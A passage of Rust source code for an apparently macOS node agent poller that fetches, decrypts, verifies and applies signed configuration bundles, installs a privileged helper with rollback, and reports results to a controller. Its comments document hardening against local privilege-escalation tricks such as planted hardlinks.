        let wrote = if as_root { root_install(next.as_bytes(), &floor_path, 0o644) } else { user_write(&floor_path, next.as_bytes(), 0o644) };
        if let Err(e) = wrote {
            crate::ui::warned(&format!("noo node fetch: release floor not recorded at {}: {e}", floor_path.display()));
        }
    }
    // No `chown -R` of ~/noomesh any more: everything above was written as
    // the user, and a recursive root chown of a user-writable tree would
    // follow a planted hardlink to any root file (H2).
    // (Re)load the agent as a LaunchDaemon in the SYSTEM domain: runs at
    // boot, no console login needed (a LaunchAgent cannot be loaded from an
    // SSH session at all — host6, 2026-09-02).
    let launchctl = |args: &[&str]| -> (i32, String) { run(launchctl_cmd().args(args)) };
    let target = format!("system/{AGENT_LABEL}");
    // Nothing the agent loads changed (a restage of bytes it already runs):
    // restarting it would only drop its connections. Only on proof — equal
    // digests AND the daemon is loaded now; otherwise the full reload below.
    let inputs_after = agent_inputs_fingerprint(base, Path::new(&daemon_plist));
    if inputs_before == inputs_after && launchctl(&["print", &target]).0 == 0 {
        crate::ui::done("noo node fetch: nothing the agent loads changed — agent left running, not restarted");
        return Ok(());
    }
    let _ = launchctl(&["bootout", &target]);
    // bootout is asynchronous: a bootstrap issued while the old instance is
    // still tearing down fails with "Bootstrap failed: 5: Input/output
    // error" (host6, 2026-09-03). Wait for the label to disappear, then
    // retry the load a few times.
    for _ in 0..15 {
        if launchctl(&["print", &target]).0 != 0 { break; }
        std::thread::sleep(std::time::Duration::from_secs(1));
    }
    let mut last = String::new();
    let mut loaded = false;
    for attempt in 0..5 {
        let (c, o) = launchctl(&["bootstrap", "system", &daemon_plist]);
        if c == 0 || o.contains("already") {
            loaded = true;
            break;
        }
        last = o;
        if attempt < 4 { std::thread::sleep(std::time::Duration::from_secs(2)); }
    }
    if !loaded {
        return Err(format!("launchctl bootstrap system failed after 5 attempts: {last}"));
    }
    let _ = launchctl(&["kickstart", "-k", &target]);
    Ok(())
}

/// The root half of `darwin_apply`, in root's stage: decrypt with the key
/// bytes the user half read, extract, take the anchors, verify, and read
/// every verified payload into memory.
fn verified_payloads(
    blob: &[u8],
    key: &[u8],
    stage: &Path,
    base: &Path,
    me: &str,
    as_root: bool,
    user_anchors: &UserAnchors,
) -> Result<Payloads, String> {
    let der = stage.join("bundle.der");
    let tarp = stage.join("bundle.tar");
    let keyp = stage.join("birth.key");
    write_new_file(&der, blob, 0o600, false).map_err(|e| format!("stage write: {e}"))?;
    write_new_file(&keyp, key, 0o600, false).map_err(|e| format!("stage write: {e}"))?;
    let (code, out) = run(Command::new(OPENSSL).args([
        "smime", "-decrypt", "-binary", "-inform", "DER",
        "-in", &der.to_string_lossy(), "-inkey", &keyp.to_string_lossy(), "-out", &tarp.to_string_lossy(),
    ]));
    let _ = std::fs::remove_file(&keyp);
    let _ = std::fs::remove_file(&der);
    if code != 0 {
        return Err(format!("bundle decrypt failed ({out}) — staged for a different birth cert? re-enroll"));
    }
    // A gzip-wrapped bundle (magic 1f 8b) is unwrapped here, after decrypt and
    // before anything reads it; the tar inside is byte-identical to the
    // uncompressed form, so every check below is unchanged. gzip ABSENT or
    // FAILING is an error with its own message (the apply report carries it),
    // not a tar parse failure on gzip bytes.
    let mut magic = [0u8; 2];
    let gzipped = std::fs::File::open(&tarp)
        .and_then(|mut f| std::io::Read::read_exact(&mut f, &mut magic))
        .is_ok() && magic == [0x1f, 0x8b];
    if gzipped {
        let gz = stage.join("bundle.tar.gz");
        let plain = stage.join("bundle.tar.plain");
        std::fs::rename(&tarp, &gz).map_err(|e| format!("stage write: {e}"))?;
        let (gcode, gout) = run(Command::new(GZIP).args(["-dc", &gz.to_string_lossy()]).stdout(std::process::Stdio::from(
            std::fs::File::create(&plain).map_err(|e| format!("stage write: {e}"))?)));
        let _ = std::fs::remove_file(&gz);
        if gcode != 0 {
            let _ = std::fs::remove_file(&plain);
            return Err(format!("bundle gzip decompress failed ({gout}) — is {GZIP} present? re-stage"));
        }
        std::fs::rename(&plain, &tarp).map_err(|e| format!("stage write: {e}"))?;
    }
    // Extracted by THIS code, not tar(1): only regular files under the fixed
    // layout are ever written, so a symlink or hardlink member cannot turn a
    // root write into a write elsewhere.
    let tar_bytes = std::fs::read(&tarp).map_err(|e| format!("stage read: {e}"))?;
    let _ = std::fs::remove_file(&tarp);
    extract_bundle(&tar_bytes, stage)?;
    // The whole trust decision (parity with noo-apply.sh §1-2): the manifest
    // must verify against the CA pinned at enroll, every kind must be known,
    // every file must hash to its manifest line. Decryptability proves only
    // that the sender had this node's PUBLIC cert, which the gateway hands
    // out — it is not authenticity. Refuse before touching a single file.
    // `me` is this box's own name, persisted at enroll — the anchor the
    // bundle's address is checked against.
    // The trust anchors a ROOT apply verifies against live in a root-owned
    // directory, not under the user's ~/noomesh: a user-writable anchor made
    // the user root.
    let anchors = if as_root {
        ensure_root_anchors(user_anchors, Path::new(ROOT_ANCHOR_DIR))?
    } else {
        base.join("pki")
    };
    verify_bundle(stage, &anchors.join("ca.crt"), me, SelfUpdate::Allowed)?;
    // Verified. Read every payload while the stage is still root's alone;
    // everything after this is decided and installed from these bytes.
    let payloads: Payloads = std::fs::read_dir(stage.join("files"))
        .map_err(|e| format!("stage read: {e}"))?
        .flatten()
        .map(|e| {
            let name = e.file_name().to_string_lossy().to_string();
            std::fs::read(e.path()).map(|b| (name, b)).map_err(|e| format!("stage read: {e}"))
        })
        .collect::<Result<_, _>>()?;
    // The env files are SOURCED by run-agent.sh /
    // run-harness.sh, so a line in them is code. Only the rendered keys, the
    // rendered PATH, and no shell beyond quoting — checked before anything
    // is installed, so a refused bundle changes nothing.
    env_payloads_ok(&payloads)?;
    Ok(payloads)
}

/// Install `noo-hostd` (root, from the verified bytes), keep the previous
/// copy, and require the NEW daemon's heartbeat — polled as the user — or
/// put the previous one back. A refusal is recorded for the apply report.
fn install_hostd(hostd_bytes: &[u8]) -> bool {
    let hostd = Path::new(HOSTD_BIN);
    let prev = PathBuf::from(format!("{HOSTD_BIN}.prev"));
    let spool = Path::new(AGENT_STATE_DIR).join("spool");
    let prev_bytes = {
        let _r = privs::root();
        if let Err(e) = hostd.parent().map_or(Ok(()), root_dir_trustworthy) {
            crate::ui::warned(&format!("noo node fetch: noo-hostd not installed: {e}"));
            note_root_refused("noo-hostd");
            return false;
        }
        std::fs::read(hostd).ok()
    };
    if let Some(p) = &prev_bytes {
        let _ = root_install(p, &prev, 0o755);
    }
    if let Err(e) = root_install(hostd_bytes, hostd, 0o755) {
        crate::ui::warned(&format!("noo node fetch: noo-hostd not installed: {e}"));
        note_root_refused("noo-hostd");
        return false;
    }
    let start = std::time::SystemTime::now();
    let install = || run(Command::new(HOSTD_BIN).args(["install", "--mode", "worker"])).0 == 0;
    // Polled lowered: the spool is the user's directory, so root does not
    // read in it (H2 third review, L5).
    let mut not_read = String::new();
    let fresh = install() && (0..20).any(|_| {
        std::thread::sleep(std::time::Duration::from_millis(500));
        let up = hostd_came_up(&spool, start);
        not_read = up.as_ref().err().map(|why| format!(" ({why})")).unwrap_or_default();
        up == Ok(true)
    });
    if fresh {
        crate::ui::done("noo node fetch: privileged helper (noo-hostd) installed and heartbeating");
    } else {
        crate::ui::warned(&format!("noo node fetch: new noo-hostd did not come up advertising harness-start{not_read} — restoring previous"));
        if let Some(p) = &prev_bytes {
            if root_install(p, hostd, 0o755).is_ok() {
                let _ = install();
            }
        }
    }
    fresh
}

/// Is there a heartbeat in `spool` from `start` or later that lists
/// harness-start? `Err` says why the heartbeat is not read.
fn hostd_came_up(spool: &Path, start: std::time::SystemTime) -> Result<bool, String> {
    Ok(crate::spool_read::heartbeat(spool)?.is_some_and(|h| h.at >= start && h.text.contains("harness-start")))
}

/// Give the agent its working directories (`claim_agent_dirs`) as root.
///
/// The spool is the AGENT's to write and hostd's (root) to read: the agent
/// queues harness-start/stop there and hostd answers. `noo-hostd install`
/// creates the directory as root, 0755, so the agent — which runs as the
/// user on this platform — could not create a command file in it and every
/// harness start was refused with "permission denied" (host6, 2026-09-22).
/// This is that step for Darwin, on every root apply, so an existing install
/// heals on its next restage.
fn reclaim_agent_dirs(user: &str) {
    let Some((uid, gid)) = user_ids(user) else {
        crate::ui::warned(&format!("noo node fetch: no uid for '{user}' — the agent's directories were not handed over"));
        return;
    };
    let _r = privs::root();
    if let Err(e) = claim_agent_dirs(Path::new(AGENT_STATE_DIR), uid, gid, true) {
        crate::ui::warned(&format!(
            "noo node fetch: {e} — the agent cannot queue harness ops until it owns {AGENT_STATE_DIR}/spool"
        ));
    }
}

/// The agent's state directory on a Mac.
const AGENT_STATE_DIR: &str = "/var/lib/noo-node-agent";
/// The directories under it the agent (running as the user) writes: the
/// hostd spool, the log-ship spill ring, the image staging area, and the held
/// model seed (node-agent-go backendrt/heldstate.go `heldStateDir`). The seed
/// was written into the state dir's root, which stays root's, so every save
/// on a Mac failed (node-mac, since 2026-11-07) and a restarted Mac agent never
/// had it (i418).
const AGENT_OWNED_DIRS: &[&str] = &["spool", "logship", "staging", "held"];

/// `state` stays root:wheel 0755 — never the user's: a user who owns it can
/// replace any entry in it, and a hardlink at `spool` would hand a root file
/// to the user (H2 third review, M3). Only its working subdirectories are
/// the user's, each opened O_DIRECTORY|O_NOFOLLOW and chowned BY DESCRIPTOR,
/// so a symlink, a regular file or a hardlink at that name is refused and
/// never chowned. `chown_state` is off only where a test cannot be root.
fn claim_agent_dirs(state: &Path, uid: u32, gid: u32, chown_state: bool) -> Result<(), String> {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let open_dir = |p: &Path| -> Result<std::fs::File, String> {
        use std::os::unix::fs::OpenOptionsExt;
        let f = std::fs::OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_DIRECTORY | libc::O_NOFOLLOW)
            .open(p)
            .map_err(|e| format!("REFUSED — {} is not a plain directory ({e})", p.display()))?;
        let m = f.metadata().map_err(|e| format!("{}: {e}", p.display()))?;
        if !m.is_dir() {
            return Err(format!("REFUSED — {} is not a plain directory", p.display()));
        }
        Ok(f)
    };
    std::fs::create_dir_all(state).map_err(|e| format!("{}: {e}", state.display()))?;
    let sf = open_dir(state)?;
    if chown_state {
        std::os::unix::fs::fchown(&sf, Some(0), Some(0)).map_err(|e| format!("{}: {e}", state.display()))?;
    }
    sf.set_permissions(std::fs::Permissions::from_mode(0o755)).map_err(|e| format!("{}: {e}", state.display()))?;
    let m = sf.metadata().map_err(|e| e.to_string())?;
    if chown_state && (m.uid() != 0 || m.mode() & 0o022 != 0) {
        return Err(format!("{} is not root's alone", state.display()));
    }
    for sub in AGENT_OWNED_DIRS {
        let d = state.join(sub);
        match std::fs::create_dir(&d) {
            Ok(()) => {}
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {}
            Err(e) => return Err(format!("{}: {e}", d.display())),
        }
        let f = open_dir(&d)?;
        std::os::unix::fs::fchown(&f, Some(uid), Some(gid)).map_err(|e| format!("chown {}: {e}", d.display()))?;
    }
    Ok(())
}

/// Move the agent's secrets into `~/noomesh/secrets/` (or back into the env
/// for an agent that cannot read files) — `agent_secret_files` in noo-apply
/// is the Linux twin.
fn agent_secrets_to_files(base: &Path, _user: &str, _as_root: bool) -> Result<(), String> {
    // Runs as the user (privs), so the files are the user's from birth and
    // root never changes their owner (H2).
    let dir = base.join("secrets");
    super::agent_secret_files::converge(&base.join("agent.env"), &dir, &base.join("bin/noo-node-agent"))?;
    Ok(())
}

/// Has this exact bundle been applied: `(skip, seed root's marker)`.
/// Root's marker decides when it exists. Without one (the first poll after
/// the upgrade that moved it into ROOT_STATE_DIR), the user's old
/// `last-bundle.sha256` may say "applied" — believed only to skip, and then
/// copied into root's marker, so every Mac does not re-apply its last bundle
/// on upgrade (which, past the freshness window, would also report a false
/// failure). Pure.
fn already_applied(root_seen: Option<&str>, user_seen: Option<&str>, sum: &str) -> (bool, bool) {
    match root_seen {
        Some(r) => (r == sum, false),
        None if user_seen == Some(sum) => (true, true),
        None => (false, false),
    }
}

/// `If-None-Match` for the bundle GET: the quoted sha of the last applied
/// bundle, and only when that is 64 lowercase hex (anything else sends no header).
fn if_none_match_for(last: Option<&str>) -> Option<String> {
    let l = last?.trim();
    (l.len() == 64 && l.bytes().all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b)))
        .then(|| format!("\"{l}\""))
}

/// What the bundle GET's status means.
#[derive(Debug, PartialEq)]
enum FetchOutcome {
    /// 200: a body follows.
    Fetched,
    /// 304: the controller's bundle is the one already applied (its sha).
    Unchanged(String),
    /// 404: nothing staged.
    NothingStaged,
    /// Anything else, including a 304 we could not have asked for.
    Failed,
}

/// Pure decision on the status code. A 304 only counts when `last` is a sha
/// we could have sent as `If-None-Match`.
fn on_status(code: u16, last: Option<&str>) -> FetchOutcome {
    match code {
        200 => FetchOutcome::Fetched,
        304 => match if_none_match_for(last) {
            Some(_) => FetchOutcome::Unchanged(last.unwrap_or_default().trim().to_string()),
            None => FetchOutcome::Failed,
        },
        404 => FetchOutcome::NothingStaged,
        _ => FetchOutcome::Failed,
    }
}

/// What the bundle GET's status does to this tick. `Some(rc)` ends the tick
/// with `rc`; `None` goes on to read the body. A 304 sends the same signed
/// fetch receipt as the unchanged path, through `receipt`, with the sha the
/// request sent, so fetched_at keeps being stamped. Nothing else is written
/// (no marker, no cadence file). `receipt` is the seam the tests observe;
/// `node_fetch` passes `send_fetch_receipt`.
fn settle_status(code: u16, last: Option<&str>, receipt: &mut dyn FnMut(&str)) -> Option<i32> {
    match on_status(code, last) {
        FetchOutcome::Fetched => None,
        FetchOutcome::Unchanged(sum) => {
            // There is no debug-level facility in crate::ui, so no line is
            // emitted: a normal line every tick is the noise this avoids.
            receipt(&sum);
            Some(0) // already applied this exact bundle
        }
        FetchOutcome::NothingStaged | FetchOutcome::Failed => Some(0),
    }
}

/// The FETCH receipt. `fetched_at` used to be stamped by the
/// GET itself — a state write any anonymous caller could make, so it meant
/// "somebody collected this ciphertext", never "this Mac did". The node has
/// no fleet secret at this point (it rides inside the bundle), so the proof
/// is its birth key. Best-effort: a receipt that does not land costs the
/// operator a progress line, never the apply.
fn send_fetch_receipt(agent: &ureq::Agent, base: &Path, url: &str, node: &str, sum: &str) {
    match birth_proof(base, "fetch", node, sum) {
        Ok(proof) => {
            let _ = agent
                .post(&format!("{url}/bootstrap/bundle/{node}/fetched"))
                .header("x-noo-birth-proof", &proof)
                .send_json(serde_json::json!({ "sha": sum }));
        }
        Err(why) => crate::ui::warned(&format!(
            "noo node fetch: cannot sign the fetch receipt, so fetched_at will not be stamped \
             (the controller's `provision --wait` will time out at the fetch stage): {why}"
        )),
    }
}

/// Write a cadence file (`expect-bundle`, `fetch-state`) as the user, by
/// rename: a root-owned copy an older applier (v0.2.103) left in the user's
/// tree is replaced instead of failing to open, silently, on every tick.
fn set_cadence(p: &Path, body: &str) {
    if let Err(e) = user_write(p, body.as_bytes(), 0o644) {
        crate::ui::warned(&format!("noo node fetch: could not write {}: {e}", p.display()));
    }
}

/// `noo node fetch --user <u>` — one poll. Exit 0 always except on a
/// decrypt/apply failure (the daemon retries next tick either way).
pub fn node_fetch(_g: &Globals, args: &[String]) -> Result<i32, Unhandled> {
    if !cfg!(target_os = "macos") {
        crate::ui::failed("noo node fetch is the macOS poller; Linux nodes run noo-fetch.sh under systemd", None);
        return Ok(2);
    }
    let mut user = String::new();
    let mut it = args.iter();
    while let Some(t) = it.next() {
        match t.as_str() {
            "--user" => user = it.next().cloned().unwrap_or_default(),
            _ => return Err(Unhandled),
        }
    }
    if user.is_empty() {
        user = run(Command::new(ID).arg("-un")).1;
    }
    // From here the poll runs as the user; root is resumed only where a
    // root path is written (H2).
    if let Err(e) = privs::drop_to(&user) {
        crate::ui::warned(&format!("noo node fetch: {e}"));
        return Ok(1);
    }
    let base = PathBuf::from(format!("/Users/{user}/noomesh"));
    let Some(node) = read_trim(&base.join("node-name")) else {
        crate::ui::warned(&format!("noo node fetch: no {}/node-name — not enrolled", base.display()));
        return Ok(0);
    };
    let Some(url) = read_trim(&base.join("controller-url")) else {
        crate::ui::warned("noo node fetch: no controller-url");
        return Ok(0);
    };
    // The re-exec pass applies the bundle the first pass was handed, not a
    // fresh fetch. The first pass used to `remove_dir_all(stage)` and the
    // second to GET again — through the adaptive cadence below, which
    // returns early two ticks in three, and against a controller row it had
    // already receipted. So the pass that SHIPS an applier fix ran the old
    // applier for every step before the CLI swap and the new one for
    // nothing: #411's root:wheel chown was in the CLI on host6 and the
    // plist stayed owned by the enrolling user (with a Linux gid) through the restage that delivered it
    // (2026-09-22). The blob travels through a file instead.
    let agent = match pinned_agent(&base) {
        Ok(a) => a,
        Err(e) => {
            crate::ui::warned(&format!("noo node fetch: {e}"));
            return Ok(0);
        }
    };
    let expect = base.join("expect-bundle");
    let state = base.join("fetch-state");
    let blob = match take_reexec_bundle(Path::new(ROOT_STATE_DIR), std::env::var("NOO_FETCH_REEXEC").is_ok()) {
        Some(b) => b,
        None => {
        // Adaptive cadence.
        // Same countdown semantics as noo-fetch.sh: expect-bundle holds the
        // fast ticks left (empty = 10); every apply attempt re-arms 10.
        if expect.exists() {
            let left: u64 = read_trim(&expect).and_then(|s| s.parse().ok()).unwrap_or(10u64).saturating_sub(1);
            if left == 0 { let _ = std::fs::remove_file(&expect); } else { set_cadence(&expect, &format!("{left}\n")); }
        } else {
            let n: u64 = read_trim(&state).and_then(|s| s.parse().ok()).unwrap_or(0) + 1;
            set_cadence(&state, &format!("{n}\n"));
            if !n.is_multiple_of(3) {
                return Ok(0);
            }
        }
        // The bundle GET alone gets a long deadline: a bundle carrying a
        // staged vendor CLI (i83 E1e) is a few hundred MB, which the agent's
        // 60 s global timeout cut off on any link under ~5 MB/s.
        // Conditional GET: the controller's ETag is the sha256 of the ciphertext,
        // which is exactly what this node records after an apply. An unchanged
        // bundle then costs a 304 and no body instead of a few hundred MB.
        // Root's marker is the one that decides, as it does for `already_applied`.
        let last_for_etag = {
            let _r = privs::root();
            read_trim(&last_bundle_path(&base, privs::is_root_process()))
        };
        let mut req = agent.get(&format!("{url}/bootstrap/bundle/{node}"));
        if let Some(v) = if_none_match_for(last_for_etag.as_deref()) {
            req = req.header("If-None-Match", &v);
        }
        let mut resp = match req
            .config().timeout_global(Some(std::time::Duration::from_secs(BUNDLE_FETCH_TIMEOUT_SECS))).build()
            .call()
        {
            Ok(r) => r,
            Err(e) => {
                crate::ui::warned(&format!("noo node fetch: controller unreachable: {e}"));
                return Ok(0);
            }
        };
        let mut receipt = |sum: &str| send_fetch_receipt(&agent, &base, &url, &node, sum);
        if let Some(rc) = settle_status(resp.status().as_u16(), last_for_etag.as_deref(), &mut receipt) {
            return Ok(rc);
        }
        let mut blob = Vec::new();
        use std::io::Read as _;
        if resp.body_mut().as_reader().read_to_end(&mut blob).is_err() || blob.is_empty() {
            return Ok(0);
        }
            blob
        }
    };
    let sum = {
        use sha2::{Digest, Sha256};
        hex::encode(Sha256::digest(&blob))
    };
    // The FETCH receipt. `fetched_at` used to be stamped by the
    // GET above — a state write any anonymous caller could make, so it meant
    // "somebody collected this ciphertext", never "this Mac did". The node has
    // no fleet secret at this point (it rides inside the bundle), so the proof
    // is its birth key. Best-effort: a receipt that does not land costs the
    // operator a progress line, never the apply.
    send_fetch_receipt(&agent, &base, &url, &node, &sum);

    let as_root = privs::is_root_process();
    // Root's record of the last bundle applied lives in root's state dir; in
    // the user's tree it could be deleted to re-arm an apply (H2 third review).
    let last = last_bundle_path(&base, as_root);
    let last_seen = { let _r = privs::root(); read_trim(&last) };
    // The user's pre-move copy, read as the user. Consulted only when root
    // has no marker yet (the first poll after the upgrade that moved it), and
    // only to SKIP: a user who forges it can at most stop an apply of this
    // bundle on their own box, never cause one.
    let user_seen = if as_root && last_seen.is_none() {
        read_trim(&base.join("last-bundle.sha256"))
    } else {
        None
    };
    let (skip, seed) = already_applied(last_seen.as_deref(), user_seen.as_deref(), &sum);
    let record_last = |sum: &str| {
        let r = if as_root {
            ensure_root_state_dir(Path::new(ROOT_STATE_DIR))
                .and_then(|()| root_install(format!("{sum}\n").as_bytes(), &last, 0o600))
        } else {
            user_write(&last, format!("{sum}\n").as_bytes(), 0o644)
        };
        if let Err(e) = r {
            crate::ui::warned(&format!("noo node fetch: could not record the applied bundle: {e}"));
        }
    };
    if skip {
        if seed {
            record_last(&sum);
        }
        return Ok(0); // already applied this exact bundle
    }
    crate::ui::step(&format!("noo node fetch: new bundle staged ({sum}) — applying"));
    // Same contract as noo-fetch.sh: best-effort, never blocks — but SIGNED,
    // and it does NOT go out at all when it cannot be signed.
    //
    // It used to post unsigned whenever the proof could not be built, which
    // meant the gateway decided — and the gateway cannot see why a Mac failed
    // to sign. What the operator got instead was a 403 and a `reason: Missing`
    // about a header the node never sent, which is a description of the
    // symptom in the wrong process. A Mac holds no fleet secret on the
    // applier-only pass either, so an unsigned report has no second credential
    // to fall back on; posting it is not a degraded success, it is a 403 with
    // the diagnosis thrown away.
    //
    // So the reason is named HERE, on the box that knows it and where the fix
    // is, and nothing unsigned is sent.
    let apply_proof = birth_proof(&base, "apply", &node, &sum);
    if let Err(why) = &apply_proof {
        crate::ui::warned(&format!(
            "noo node fetch: cannot sign the apply report, so this apply's outcome will NOT \
             reach the controller (`provision --wait` and `rotate-signing-key` will report it \
             as unknown, whatever the apply actually did): {why}"
        ));
    }
    let report = |rc: i64, msg: &str| {
        let Ok(p) = apply_proof.as_deref() else { return };
        // The apply may have restarted tailscaled (host-telemetry does, via
        // launchctl), so the link is down for a few seconds: a transport
        // failure is retried for REPORT_WINDOW, an HTTP answer is final.
        let sent = post_with_transport_retry(
            REPORT_WINDOW,
            REPORT_STEP,
            || {
                agent
                    .post(&format!("{url}/bootstrap/bundle/{node}/applied"))
                    .header("x-noo-birth-proof", p)
                    .send_json(serde_json::json!({ "sha": sum, "rc": rc, "msg": msg }))
                    .map(|r| r.status().as_u16())
                    .map_err(|e| e.to_string())
            },
            std::thread::sleep,
        );
        match sent {
            Ok(code) if (200..300).contains(&code) => {
                eprintln!("noo node fetch: apply report delivered (HTTP {code})")
            }
            Ok(code) => eprintln!("noo node fetch: apply report refused (HTTP {code})"),
            Err(why) => eprintln!(
                "noo node fetch: apply report: controller unreachable for {} s after the apply — tailscaled restart? ({why})",
                REPORT_WINDOW.as_secs()
            ),
        }
    };
    match darwin_apply(&blob, &base, &user, &node, as_root) {
        Err(e) if e == REEXEC => {
            // Same bundle, new CLI: the re-exec applies THIS blob, handed
            // over through a root-only file, rather than fetching again.
            println!("noo node fetch: re-running this apply under the updated CLI");
            {
                let _r = privs::root();
                let _ = std::fs::remove_file(&last);
            }
            if let Err(why) = leave_reexec_bundle(Path::new(ROOT_STATE_DIR), &blob) {
                crate::ui::warned(&format!("noo node fetch: could not hand the bundle to the updated CLI ({why}) — it will fetch again"));
            }
            // Root executes this file: it must be root's, in a directory
            // only root can write (H2 third review).
            let _r = privs::root();
            if let Err(e) = root_exec_trustworthy(Path::new(NOO_ROOT_BIN)) {
                crate::ui::warned(&format!("noo node fetch: not re-running under {NOO_ROOT_BIN}: {e}"));
                return Ok(1);
            }
            let st = Command::new(NOO_ROOT_BIN)
                .args(["node", "fetch", "--user", &user])
                .env_clear()
                .env("PATH", SAFE_PATH)
                .env("NOO_FETCH_REEXEC", "1")
                .status();
            Ok(st.ok().and_then(|s| s.code()).unwrap_or(1))
        }
        Err(e) if e == TEARDOWN => {
            // The identity tree is gone, so there is no last-bundle marker
            // to write and the next tick (if any) reports "not enrolled".
            crate::ui::close_done("noo node fetch: teardown applied — this Mac has left the fleet");
            let detail = TEARDOWN_DETAIL.lock().ok().and_then(|g| g.clone());
            report(0, &match detail {
                Some(d) => format!("teardown applied; {d}"),
                None => "teardown applied".to_string(),
            });
            // Boot the fetch daemon (this very process's parent job) out
            // from a detached child, AFTER the report above has gone.
            let script = format!(
                "/bin/sleep 3; {LAUNCHCTL} bootout system/{FETCH_LABEL}; /bin/rm -f /Library/LaunchDaemons/{FETCH_LABEL}.plist");
            let mut fin = Command::new(if as_root { SH } else { SUDO });
            if !as_root { fin.arg(SH); }
            let _r = privs::root();
            let _ = fin.args(["-c", &script])
                .env_clear()
                .env("PATH", SAFE_PATH)
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn();
            Ok(0)
        }
        Ok(()) => {
            if as_root {
                refresh_fetch_plist(&user);
            }
            record_last(&sum);
            set_cadence(&expect, "10\n");
            set_cadence(&state, "0\n");
            let refused = root_refused();
            if refused.is_empty() {
                crate::ui::close_done(&format!("noo node fetch: applied — agent (re)loaded as {AGENT_LABEL}"));
            } else {
                crate::ui::close_done(&format!(
                    "noo node fetch: applied — agent (re)loaded as {AGENT_LABEL}, but root REFUSED to install: {} \
                     (their directory is not root's alone; the report says so)",
                    refused.join(", ")
                ));
            }
            let shas = with_installed_vendor_shas(binary_shas(), &base);
            let msg = with_binary_summary(apply_report_msg(&last_verified(), &refused), &binary_outcomes(), &shas);
            report(0, &format!("{msg}{}", release_check_note(&base, as_root)));
            Ok(0)
        }
        Err(e) => {
            record_last(&sum);
            set_cadence(&expect, "10\n");
            crate::ui::close_failed(&format!("noo node fetch: apply failed: {e}"), None);
            crate::ui::guide(&[
                (&format!("noo cluster provision {node}"), "on the controller: re-stage the bundle; this poller retries on its next tick"),
                (&format!("sudo launchctl print system/{AGENT_LABEL}"), "the agent's launchd state if the apply left it unloaded"),
            ]);
            let refused = root_refused();
            let msg = if refused.is_empty() { e.clone() } else { format!("{e} {ROOT_REFUSED_TAG} {}", refused.join(",")) };
            report(trailing_code(&e), &msg);
            Ok(1)
        }
    }
}

/// How long the apply report keeps trying while the controller is unreachable.
const REPORT_WINDOW: std::time::Duration = std::time::Duration::from_secs(90);
const REPORT_STEP: std::time::Duration = std::time::Duration::from_secs(10);

/// POST with retry on TRANSPORT failure only. `send` returns the HTTP status
/// of an answer (any status: the agent does not turn them into errors) or the
/// transport error. An answer is a verdict and ends the loop; "no route" is
/// not an answer, so it is retried every `step` until `window` has passed
/// (a fetch is not a delivery, and neither is a connect error).
fn post_with_transport_retry(
    window: std::time::Duration,
    step: std::time::Duration,
    mut send: impl FnMut() -> Result<u16, String>,
    mut sleep: impl FnMut(std::time::Duration),
) -> Result<u16, String> {
    let mut waited = std::time::Duration::ZERO;
    loop {
        match send() {
            Ok(code) => return Ok(code),
            Err(why) if waited >= window => return Err(why),
            Err(_) => {
                sleep(step);
                waited += step;
            }
        }
    }
}

#[cfg(test)]
mod report_retry_tests {
    use super::post_with_transport_retry;
    use std::time::Duration;

    const W: Duration = Duration::from_secs(90);
    const S: Duration = Duration::from_secs(10);

    #[test]
    fn a_report_sent_while_the_link_is_down_is_retried_until_it_lands() {
        let mut calls = 0;
        let mut slept = Vec::new();
        let r = post_with_transport_retry(
            W,
            S,
            || {
                calls += 1;
                if calls <= 3 { Err("network is unreachable".into()) } else { Ok(200) }
            },
            |d| slept.push(d),
        );
        assert_eq!(r, Ok(200));
        assert_eq!(calls, 4);
        assert_eq!(slept, vec![S, S, S]);
    }

    #[test]
    fn an_http_answer_is_a_verdict_and_is_not_retried() {
        let mut calls = 0;
        let r = post_with_transport_retry(W, S, || { calls += 1; Ok(403) }, |_| panic!("must not wait"));
        assert_eq!(r, Ok(403));
        assert_eq!(calls, 1);
    }

    #[test]
    fn a_controller_that_never_answers_is_given_up_on_after_the_window() {
        let mut calls = 0;
        let r = post_with_transport_retry(W, S, || { calls += 1; Err("down".into()) }, |_| {});
        assert_eq!(r, Err("down".to_string()));
        assert_eq!(calls, 10);
    }
}

/// Keep the installed fetch daemon plist current (root only): a Mac enrolled
/// before its log moved out of /tmp gets the new path on its next load. The
/// file is ours, root:wheel; launchd reads it at the next bootstrap.
fn refresh_fetch_plist(user: &str) {
    let _r = privs::root();
    let dst = format!("/Library/LaunchDaemons/{FETCH_LABEL}.plist");
    let want = fetch_daemon_plist(user, NOO_ROOT_BIN);
    if std::fs::read_to_string(&dst).ok().as_deref() == Some(want.as_str()) {
        return;
    }
    if let Err(e) = root_install(want.as_bytes(), Path::new(&dst), 0o644) {
        crate::ui::warned(&format!("noo node fetch: fetch daemon plist not refreshed: {e}"));
    }
}

/// The fetch LaunchDaemon plist (installed by enroll on macOS).
pub(crate) fn fetch_daemon_plist(user: &str, noo_bin: &str) -> String {
    format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>Label</key><string>{FETCH_LABEL}</string>
  <key>ProgramArguments</key><array>
    <string>{noo_bin}</string><string>node</string><string>fetch</string><string>--user</string><string>{user}</string>
  </array>
  <key>StartInterval</key><integer>60</integer>
  <key>RunAtLoad</key><true/>
  <key>StandardOutPath</key><string>{FETCH_LOG}</string>
  <key>StandardErrorPath</key><string>{FETCH_LOG}</string>
</dict></plist>
"#
    )
}

/// Kinds this applier installs — the Linux noo-apply.sh list plus the two
/// Mac-only kinds (`agent-plist`, `run-agent`). A bundle naming anything
/// else is newer than this CLI: refuse, never partially apply.
/// Install a bundled CLI that is newer than this binary and ask the caller
/// to re-run under it. `Ok(None)` when there is nothing to do.
///
/// Mirrors `scripts/noo-apply.sh`'s applier self-update: the payload is
/// checked against the SIGNED manifest before it is written, the swap is
/// atomic, and `NOO_FETCH_REEXEC` stops a loop. Only the root daemon does
/// this — an unprivileged run has nowhere to put `/usr/local/bin/noo` and
/// should report the refusal rather than pretend.
fn self_update_and_reexec(
    manifest: &str,
    files: &std::path::Path,
) -> Result<Option<String>, String> {
    if std::env::var("NOO_FETCH_REEXEC").is_ok() || !privs::is_root_process() {
        return Ok(None);
    }
